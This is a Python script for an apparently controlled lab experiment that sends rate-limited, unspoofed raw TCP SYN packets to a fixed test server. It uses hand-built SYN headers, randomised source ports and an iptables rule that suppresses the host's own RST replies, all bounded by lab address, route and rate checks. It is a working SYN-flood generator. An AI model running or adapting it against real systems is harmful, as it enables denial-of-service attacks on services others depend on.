#!/usr/bin/python3
"""Bounded, unspoofed SYN-only traffic to this lab's fixed HTTP target."""
import sys
from pathlib import Path as _ConfigPath
sys.path.insert(0, str(_ConfigPath(__file__).resolve().parents[2] / "bin"))
from lab_config import load_config

import argparse
import contextlib
import fcntl
import json
import os
from pathlib import Path
import random
import signal
import socket
import struct
import subprocess
import time

SOURCE, TARGET, PORT = "10.77.1.10", "10.77.2.10", 8080
CHAIN = "SYNFLOOD-EXPERIMENT-RST"


def iptables(*args, check=True):
    return subprocess.run(["iptables", *args], check=check, capture_output=True,
                          text=True, timeout=5)


def checksum(data):
    if len(data) % 2:
        data += b"\0"
    total = sum(struct.unpack("!" + "H" * (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xffff) + (total >> 16)
    return (~total) & 0xffff


def syn_header(source_port, sequence):
    header = struct.pack("!HHIIBBHHH", source_port, PORT, sequence, 0,
                         5 << 4, 2, 64240, 0, 0)
    pseudo = socket.inet_aton(SOURCE) + socket.inet_aton(TARGET)
    pseudo += struct.pack("!BBH", 0, socket.IPPROTO_TCP, len(header))
    value = checksum(pseudo + header)
    return header[:16] + struct.pack("!H", value) + header[18:]


@contextlib.contextmanager
def suppress_local_resets():
    """Keep the host kernel from resetting raw SYN-ACKs; touch only our chain."""
    with open("/run/synflood-generator.lock", "w") as lock:
        fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
        jump = ["OUTPUT", "-p", "tcp", "-s", SOURCE, "-d", TARGET,
                "--sport", "30000:60999", "--dport", str(PORT),
                "--tcp-flags", "RST", "RST", "-j", CHAIN]
        created = installed = False
        try:
            # Fail on a stale/pre-existing chain rather than taking ownership.
            iptables("-N", CHAIN)
            created = True
            iptables("-A", CHAIN, "-j", "DROP")
            iptables("-I", jump[0], "1", *jump[1:])
            installed = True
            yield
        finally:
            if installed:
                iptables("-D", *jump)
            if created:
                iptables("-F", CHAIN)
                iptables("-X", CHAIN)


def interrupted(signum, frame):
    raise InterruptedError("SYN generation interrupted")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--rate", type=int, default=200)
    parser.add_argument("--duration", type=float, default=6)
    parser.add_argument("--seed", type=int, default=None)
    parser.add_argument("--settle", type=float, default=3)
    args = parser.parse_args()
    global PORT
    config = load_config()
    PORT = config["port"]
    args.seed = config["workload_seed"] if args.seed is None else args.seed
    if (not 1 <= args.rate <= 500 or not 1 <= args.duration <= 60
            or not 2 <= args.settle <= 10):
        parser.error("Use rate 1..500 SYN/s, duration 1..60 s, settle 2..10 s")
    if os.geteuid() != 0:
        parser.error("Run with sudo inside the lab attacker container")
    route = subprocess.check_output(["ip", "route", "get", TARGET], text=True)
    if "via 10.77.1.1" not in route or "src " + SOURCE not in route:
        parser.error("Expected attacker address and lab route were not found")
    signal.signal(signal.SIGTERM, interrupted)
    signal.signal(signal.SIGINT, interrupted)
    rng = random.Random(args.seed)
    # A fresh source port per SYN; no reuse during a bounded run.
    ports = rng.sample(range(30000, 61000), int(args.rate * args.duration))
    started = time.time()
    sent = 0
    first_syn_sent = None
    with suppress_local_resets(), socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                               socket.IPPROTO_TCP) as sender:
        sender.bind((SOURCE, 0))
        begin = time.monotonic()
        deadline = begin + args.duration
        next_send = begin
        for port in ports:
            wait = next_send - time.monotonic()
            if wait > 0:
                time.sleep(wait)
            if time.monotonic() >= deadline:
                break
            if first_syn_sent is None:
                first_syn_sent = time.time()
            sender.sendto(syn_header(port, rng.getrandbits(32)), (TARGET, PORT))
            sent += 1
            # Do not send a catch-up burst if scheduling falls behind.
            next_send = max(next_send + 1 / args.rate, time.monotonic())
        remaining = deadline - time.monotonic()
        if remaining > 0:
            time.sleep(remaining)
        elapsed = time.monotonic() - begin
        traffic_ended = time.time()
        # Preserve the final attempts through the observation horizon.
        time.sleep(args.settle)
        rule = iptables("-L", CHAIN, "-n", "-v", "-x").stdout
    print(json.dumps({"source": SOURCE, "target": TARGET, "port": PORT,
                      "seed": args.seed, "configured_rate": args.rate,
                      "duration_seconds": args.duration,
                      "started": started, "first_syn_sent": first_syn_sent, "traffic_ended": traffic_ended,
                      "ended": time.time(), "settle_seconds": args.settle, "sent": sent,
                      "achieved_rate": sent / elapsed,
                      "reset_drop_counters": rule,
                      "reset_rule_removed": True}, indent=2))


if __name__ == "__main__":
    main()

